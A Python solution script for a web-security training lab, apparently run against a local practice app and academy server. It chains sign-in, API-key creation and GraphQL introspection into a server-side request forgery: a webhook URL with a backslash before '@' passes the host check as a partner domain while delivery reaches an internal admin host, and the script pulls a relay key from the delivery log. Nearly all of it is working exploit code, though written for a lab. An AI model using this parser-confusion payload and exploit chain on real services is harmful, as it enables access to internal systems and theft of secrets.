#!/usr/bin/env python3
"""GQL-VH-04 · Bundled in: webhooks imported with importIntegrations(bundle: JSON!) are stored as the bundle has them
and checked by the dispatcher before each delivery. The check reads the host with urllib.parse (everything after the
last "@"), but the HTTP client ends the authority at a backslash, so http://admin.nexalink.internal\\@hooks.acmecrm.example/../relay/key
is checked as the partner and delivered to the Ops Console. The delivery log keeps the first 1 KB of the answer.

Standard library only. Usage:
  python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password '…'
Exit 0 once the academy shows the lab solved; non-zero when a step is refused (the patched build).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "gql-vh-04-integration-bundle"
DIRECT = "http://admin.nexalink.internal/relay/key"
SPLIT = "http://admin.nexalink.internal\\@hooks.acmecrm.example/../relay/key"
IMPORT = """mutation Import($bundle: JSON!) {
  importIntegrations(bundle: $bundle) { imported skipped webhooks { id name url } }
}"""
PING = """mutation Ping($id: ID!) { pingWebhook(id: $id) { outcome statusCode response } }"""
INTROSPECT = """{ __schema { mutationType { fields { name args { name type { kind name ofType { name } } } } } } }"""


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, body: bytes | None = None, headers: dict | None = None):
        url = path if path.startswith("http") else self.base + path
        req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
        try:
            with self.opener.open(req, timeout=60) as r:
                return r.status, dict(r.headers.items()), r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read().decode("utf-8", "replace")

    def form(self, path: str, fields: dict):
        return self.request("POST", path, urllib.parse.urlencode(fields, doseq=True).encode(),
                            {"Content-Type": "application/x-www-form-urlencoded"})


def csrf_of(page: str) -> str:
    m = re.search(r'<meta name="csrf-token" content="([^"]+)"', page) or \
        re.search(r'name="csrf_token" value="([^"]+)"', page)
    if not m:
        sys.exit("no CSRF token on the page")
    return html.unescape(m.group(1))


def sign_in(app: Client, user: str, password: str) -> str:
    _s, _h, page = app.request("GET", "/login")
    status, _h, _b = app.form("/login", {"username": user, "password": password, "csrf_token": csrf_of(page)})
    if status not in (302, 303):
        sys.exit(f"sign-in failed: HTTP {status}")
    return csrf_of(app.request("GET", "/")[2])


def api_key(app: Client, csrf: str) -> str:
    """Settings → API keys shows a new key once; at the limit of 10 the old ones are revoked first."""
    for _attempt in range(2):
        status, headers, page = app.form("/settings/api-keys", {"name": "partner setup", "csrf_token": csrf})
        if status in (302, 303):
            page = app.request("GET", headers.get("Location", "/settings/api-keys"))[2]
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', app.request("GET", "/settings/api-keys")[2]):
            app.form(f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
    sys.exit("no API key shown")


def wait_solved(academy: str, seconds: float = 20) -> bool:
    client = Client(academy)
    deadline = time.time() + seconds
    while time.time() < deadline:
        status, _h, body = client.request("GET", f"/labs/{LAB}/status", headers={"Accept": "application/json"})
        if status == 200 and json.loads(body).get("solved"):
            return True
        time.sleep(1)
    return False


def graphql(api: Client, key: str, query: str, variables: dict | None = None) -> dict:
    payload = json.dumps({"query": query, "variables": variables or {}}).encode()
    status, _h, body = api.request("POST", "/graphql", payload, {"Authorization": f"Bearer {key}",
                                                                 "Content-Type": "application/json",
                                                                 "Accept": "application/json"})
    try:
        doc = json.loads(body)
    except ValueError:
        sys.exit(f"/graphql answered HTTP {status}: {body[:200]}")
    if doc.get("errors"):
        print("   errors:", "; ".join(e.get("message", "") for e in doc["errors"]))
    return doc.get("data") or {}


def import_one(api: Client, key: str, name: str, url: str) -> str | None:
    data = graphql(api, key, IMPORT, {"bundle": {"webhooks": [{"name": name, "url": url,
                                                                "events": ["collection.exported"]}]}})
    hooks = (data.get("importIntegrations") or {}).get("webhooks") or []
    return hooks[0]["id"] if hooks else None


def ping(api: Client, key: str, hook_id: str) -> dict:
    return graphql(api, key, PING, {"id": hook_id}).get("pingWebhook") or {}


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()

    app = Client(args.app)
    csrf = sign_in(app, args.user, args.password)
    key = api_key(app, csrf)
    api = Client(args.app)                       # a partner setup tool with an API key: no browser session
    print("1. signed in and created an API key")

    fields = (graphql(api, key, INTROSPECT).get("__schema") or {}).get("mutationType", {}).get("fields", [])
    names = sorted(f["name"] for f in fields)
    print("2. mutations:", ", ".join(n for n in names if "ntegration" in n or "ebhook" in n))

    hook = import_one(api, key, "Ops relay", DIRECT)
    if hook is None:
        print("3. the bundle was not imported")
        return 1
    d = ping(api, key, hook)
    print(f"3. imported {DIRECT} as webhook {hook}; ping: {d.get('outcome')}: {d.get('response')}")

    hook = import_one(api, key, "Acme CRM relay", SPLIT)
    if hook is None:
        print("4. the bundle was not imported")
        return 1
    d = ping(api, key, hook)
    print(f"4. imported {SPLIT} as webhook {hook}; ping: {d.get('outcome')} HTTP {d.get('statusCode')}")
    m = re.search(r"relay key: <code>([^<]+)</code>", d.get("response") or "")
    if not m:
        print(f"5. the delivery shows no relay key: {(d.get('response') or '')[:160]}")
        return 1
    print(f"5. the delivery log shows the Ops Console's webhook relay key: {m.group(1)}")

    if wait_solved(args.academy):
        print("solved")
        return 0
    print("the academy did not record a solve")
    return 1


if __name__ == "__main__":
    sys.exit(main())
